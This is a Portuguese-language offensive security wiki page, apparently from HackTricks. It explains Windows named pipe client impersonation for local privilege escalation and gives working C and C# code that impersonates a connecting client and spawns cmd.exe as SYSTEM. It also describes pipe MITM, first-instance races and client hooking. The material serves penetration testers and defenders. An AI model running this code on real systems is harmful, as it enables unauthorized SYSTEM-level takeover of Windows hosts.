# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Falsificação de identidade de cliente de Named Pipe

{{#include ../../banners/hacktricks-training.md}}

A representação de cliente por Named Pipe é um mecanismo de escalonamento local de privilégios que permite que uma thread de servidor de named pipe adote o contexto de segurança de um cliente que se conecta a ela. Na prática, um invasor capaz de executar código com SeImpersonatePrivilege pode induzir um cliente privilegiado (por exemplo, um serviço SYSTEM) a se conectar a um pipe controlado pelo invasor e chamar ImpersonateNamedPipeClient, duplicar o token resultante como um token primário e iniciar um processo como o cliente (geralmente NT AUTHORITY\SYSTEM).<sup>[[2]](#references)</sup>

Esta página se concentra na técnica principal. Para cadeias de exploração completas que induzem o SYSTEM a se conectar ao seu pipe, consulte as páginas da família Potato mencionadas abaixo.

## <span class="translation-source-anchor" id="tldr"></span>Em resumo
- Criar um named pipe: \\.\pipe\<random> e aguardar uma conexão.
- Fazer com que um componente privilegiado se conecte a ele (spooler/DCOM/EFSRPC/etc.).
- Ler pelo menos uma mensagem do pipe e, em seguida, chamar ImpersonateNamedPipeClient.
- Abrir o token de representação da thread atual, chamar DuplicateTokenEx(TokenPrimary) e CreateProcessWithTokenW/CreateProcessAsUser para obter um processo SYSTEM.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Requisitos e APIs principais
- Privilégios normalmente necessários para o processo/thread chamador:
  - SeImpersonatePrivilege para representar com êxito um cliente conectado e usar CreateProcessWithTokenW.
  - Como alternativa, após representar o SYSTEM, você pode usar CreateProcessAsUser, que pode exigir SeAssignPrimaryTokenPrivilege e SeIncreaseQuotaPrivilege (esses privilégios são atendidos quando você está representando o SYSTEM).
- APIs principais usadas:<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile (é necessário ler pelo menos uma mensagem antes da representação)
  - ImpersonateNamedPipeClient e RevertToSelf
  - OpenThreadToken, DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW ou CreateProcessAsUser
- Nível de representação: para realizar ações úteis localmente, o cliente deve permitir SecurityImpersonation (padrão em muitos clientes RPC/named-pipe locais). Os clientes podem reduzir esse nível usando SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION ao abrir o pipe.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Fluxo de trabalho mínimo do Win32 (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- Se ImpersonateNamedPipeClient retornar ERROR_CANNOT_IMPERSONATE (1368), confirme que você leu primeiro do pipe e que o cliente não restringiu a representação ao nível Identification.
- Prefira DuplicateTokenEx com SecurityImpersonation e TokenPrimary para criar um token primário adequado à criação de processos.

## <span class="translation-source-anchor" id="net-quick-example"></span>Exemplo rápido em .NET
No .NET, NamedPipeServerStream pode representar um cliente usando RunAsClient. Após assumir a identidade do cliente, duplique o token do thread e crie um processo.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Gatilhos/indução comuns para fazer o SYSTEM se conectar ao seu pipe
Estas técnicas induzem serviços privilegiados a se conectar ao seu pipe nomeado, para que você possa representá-los:
- Gatilho RPC do Print Spooler (PrintSpoofer)
- Variantes de ativação DCOM/reflexão NTLM (RoguePotato/JuicyPotato[NG], GodPotato)
- Pipes EFSRPC (EfsPotato/SharpEfsPotato)

Veja aqui detalhes de uso e compatibilidade:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Se você precisa apenas de um exemplo completo de criação do pipe e representação para iniciar um processo como SYSTEM a partir de um gatilho de serviço, veja:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Abuso de IPC por pipe nomeado e MITM (ACLs, corridas de primeira instância, interceptação de cliente)

Quando um serviço privilegiado e um processo com poucos privilégios se comunicam por meio de `\\.\pipe\...`, trate o pipe como qualquer outro limite de IPC não confiável. Além da representação clássica no lado do servidor, ACLs fracas de pipe, sinalizadores de criação inseguros e decisões de confiança no lado do cliente podem se tornar primitivas locais de escalonamento de privilégios.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Enumere primeiro os pipes candidatos
- Liste pipes rapidamente no PowerShell: `Get-ChildItem \\.\pipe\`
- O `pipelist64.exe` do Sysinternals é útil para identificar a quantidade de instâncias e pipes de instância única.
- Dê prioridade aos nomes usados por serviços executados como `SYSTEM`, especialmente auxiliares, atualizadores, inicializadores e intermediários de interface.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>MITM por meio de DACLs permissivas e instâncias adicionais de pipe
- Qualquer processo que possa se comunicar com um servidor privilegiado já pode testar seu protocolo e procurar verbos privilegiados.<sup>[[7]](#references)</sup>
- O caso mais interessante é quando a DACL concede `FILE_GENERIC_WRITE`/`GENERIC_WRITE` no objeto pipe. Em pipes nomeados, isso inclui implicitamente `FILE_CREATE_PIPE_INSTANCE` (`FILE_APPEND_DATA` compartilha o mesmo bit), então um invasor pode criar outra instância de servidor com o mesmo nome.
- Como as instâncias são associadas na ordem FIFO, instâncias criadas pelo invasor e legítimas podem se intercalar: crie uma instância maliciosa com `CreateNamedPipe`, depois abra o mesmo nome de pipe com `CreateFile` e aguarde um cliente legítimo se conectar à instância maliciosa do servidor.
- Resultado: observar, modificar, retransmitir ou dessincronizar IPC privilegiado sem precisar controlar o processo do servidor original.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Corrida de primeira instância nos descritores de segurança do pipe
- `lpSecurityAttributes` define a DACL apenas quando a primeira instância de um nome de pipe é criada.<sup>[[4]](#references)[[7]](#references)</sup>
- Se um serviço privilegiado iniciar com atraso e não usar `FILE_FLAG_FIRST_PIPE_INSTANCE`, um invasor poderá pré-criar o nome do pipe com uma DACL permissiva e, em seguida, deixar o serviço criar instâncias posteriores sob o contexto de segurança escolhido pelo invasor.
- Isso transforma a inicialização do serviço em uma condição de corrida: vença a disputa pela primeira instância e, em seguida, conecte-se aos clientes posteriores ou faça um ataque MITM usando a ACL enfraquecida.
- Uma medida de mitigação para defensores e um ponto-chave de análise para atacantes: verifique se `CreateNamedPipe(..., dwOpenMode, ...)` inclui `FILE_FLAG_FIRST_PIPE_INSTANCE`. Caso contrário, teste a criação prévia antes de o serviço iniciar.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>Verificações de PID/assinatura são medidas de proteção, não uma fronteira de segurança
- Alguns produtos tentam restringir o acesso verificando `GetNamedPipeClientProcessId`, o caminho da imagem do processo ou o signatário Authenticode do cliente que está se conectando.<sup>[[7]](#references)</sup>
- Isso só ajuda até você injetar código no cliente legítimo: uma vez dentro do processo confiável, você herda exatamente o contexto de PID/imagem/assinatura que o servidor espera.
- Em aplicativos de desktop com processos separados, instrumentar o processo de interface/auxiliar com poucos privilégios costuma ser mais fácil do que atacar diretamente o serviço `SYSTEM`.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Aplique hooks no cliente de acordo com seu modelo de E/S
- E/S síncrona: intercepte `NtWriteFile` antes que a chamada de sistema consuma o buffer e inspecione/altere `NtReadFile` após seu retorno.<sup>[[7]](#references)</sup>
- E/S sobreposta: armazene o `OVERLAPPED`/`IoStatusBlock` observado em `NtReadFile` e, em seguida, inspecione o buffer depois que `GetOverlappedResult` retornar ou a espera relevante for concluída.
- Portas de conclusão: `GetQueuedCompletionStatus` chega a `NtRemoveIoCompletion`; o `ApcContext` retornado aponta para o `OVERLAPPED` usado pela leitura original, que é o ponto certo para localizar o buffer já preenchido.
- Rotinas de conclusão (`ReadFileEx`): o callback de conclusão é chamado como uma APC. Se quiser adulterar os dados retornados ou injetar respostas sintéticas, aplique um hook à rotina de conclusão real e, para injeção personalizada, use um despachante de `QueueUserAPC` com um argumento, que reconstrua os três argumentos esperados pela rotina.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Observações sobre ferramentas
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) encaminha o tráfego de named pipes por meio de uma DLL auxiliar injetada e oferece um fluxo de trabalho semelhante ao do Burp para edição e repetição.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) adota uma abordagem baseada no Frida e se concentra em aplicar hooks a `NtReadFile`/`NtWriteFile` e nos pontos de interceptação assíncronos/de conclusão mencionados acima, encaminhando depois o tráfego para um fluxo de trabalho de edição baseado em WebSocket.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Considerações operacionais
- Named pipes têm baixa latência; pausas longas durante a edição de buffers podem travar serviços frágeis.<sup>[[7]](#references)</sup>
- Clientes orientados a E/S sobreposta/portas de conclusão/APC exigem hooks diferentes dos desvios simples de `ReadFile`/`WriteFile`.
- A injeção no cliente confiável é ruidosa e, em geral, é melhor reservá-la para o desenvolvimento de exploits, a engenharia reversa de protocolos ou testes fuzzing em laboratório local.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Solução de problemas e armadilhas comuns
- É necessário ler pelo menos uma mensagem do pipe antes de chamar ImpersonateNamedPipeClient; caso contrário, você receberá ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- Se o cliente se conectar com SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION, o servidor não poderá se passar por ele completamente; verifique o nível de representação do token usando GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW exige SeImpersonatePrivilege no processo chamador. Se a chamada falhar com ERROR_PRIVILEGE_NOT_HELD (1314), use CreateProcessAsUser depois de já ter assumido a identidade de SYSTEM.
- Se você reforçar a segurança do pipe, garanta que o descritor de segurança permita que o serviço de destino se conecte; por padrão, o acesso a pipes em \\.\pipe é regido pela DACL do servidor.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [documentação de ImpersonateNamedPipeClient do Windows](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: escalada de privilégios por meio de named pipes do Windows](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: segurança e direitos de acesso a named pipes](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: função CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: servidor de named pipe usando rotinas de conclusão](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – uma ferramenta de proxy para named pipes do Windows](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: interceptação de named pipes do Windows](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: isso_não_é_um_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
